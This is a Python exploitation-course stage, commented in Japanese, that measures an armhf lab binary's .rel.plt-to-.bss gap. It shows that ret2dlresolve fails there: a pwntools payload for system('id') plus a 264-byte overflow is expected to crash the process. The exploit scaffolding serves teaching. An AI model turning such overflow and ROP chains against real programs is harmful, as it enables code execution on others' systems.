"""ret2dlresolve は題材のリンカ配置では届かない（Lv21・理由つき SKIP）。

aarch64 Lv21 / x64 Lv21 と対になる講義。armhf では偽の `Elf32_Rel` を置ける書き込み可能
領域（`.bss`）が `.rel.plt` から **約 130KB 離れている**ため、32bit の `reloc_arg`
（`JMPREL` からの相対）で `_dl_fixup` が辿れる範囲に収まらない。

**実測（この段階が確かめること）**:
  * `.rel.plt` と `.bss` の距離（readelf）
  * pwntools も `Ret2dlresolve is likely impossible in this ELF` と言う
  * 実際に撃つと SIGSEGV
"""
import shutil
import subprocess

from pwn import ELF, ROP, Ret2dlresolvePayload

from .common import *

REASON = ".rel.plt と .bss が約130KB 離れており、32bit の reloc_arg では _dl_fixup が辿れない"


def run() -> bool:
    name = "hello_armhf_pivot"           # .bss に 4KB 読める題材
    elf = ELF(binary(name), checksec=False)
    readelf = shutil.which("arm-linux-gnueabihf-readelf") or shutil.which("readelf") or "arm-linux-gnueabihf-readelf"
    out = subprocess.run([readelf, "-SW", binary(name)],
                         capture_output=True, text=True, timeout=20).stdout
    def addr(sect):
        for line in out.splitlines():
            parts = line.split()
            # readelf の行は `[ 9] .rel.plt REL ...`。括弧のせいで parts[1] はセクション名に
            # ならないので、名前が含まれる行を拾う。
            if sect in parts:
                return int(parts[parts.index(sect) + 2], 16)
        return None

    rel = addr(".rel.plt")
    bss = addr(".bss")
    if rel is None or bss is None:
        log.failure(f"readelf から読めなかった（.rel.plt={rel} .bss={bss}）")
        return False
    dist = bss - rel
    log.info(f".rel.plt={rel:#x} .bss={bss:#x} 距離={dist:#x}（{dist} バイト）")

    dl = Ret2dlresolvePayload(elf, symbol="system", args=["id"], data_addr=elf.symbols["g_stage"])

    # チェーンを組もうとすると pwntools が「この ELF では無理」と判断して例外を投げる
    # （実測: PwnlibException: Could not satisfy setRegisters({'r0': ...'})、警告
    #  `Ret2dlresolve is likely impossible in this ELF (too big gap ...)` 付き）。
    built = None
    try:
        rop = ROP(elf)
        rop.ret2dlresolve(dl)
        built = rop.chain()
    except Exception as e:                      # noqa: BLE001
        log.info(f"pwntools も組めなかった: {e.__class__.__name__}: {e}")

    rc = None
    if built is not None:
        io = spawn(name)
        io.send(dl.payload.ljust(4096, b"\x00"))
        io.send(b"A" * 264 + built)
        io.shutdown("send")
        io.recvall(timeout=8)
        rc = io.poll()
        io.close()
        log.info(f"実際に撃つと rc={rc}（-11 = SIGSEGV）")

    # 距離の下限。`0x10000`（64KB）だと緩すぎて、配置が縮んでも通ってしまう。
    # 実測は 0x1fcd4（130260 バイト ≒ 130KB）なので、その少し下を下限にする。
    MIN_GAP = 0x1F000
    ok = dist > MIN_GAP and (built is None or rc in (-11, -6))
    if ok:
        log.success(f"この配置では成立しないことを確認（{REASON}）")
    else:
        log.failure("前提が変わった（距離か終了コードが想定外）— SKIP の根拠を見直す")
    return ok
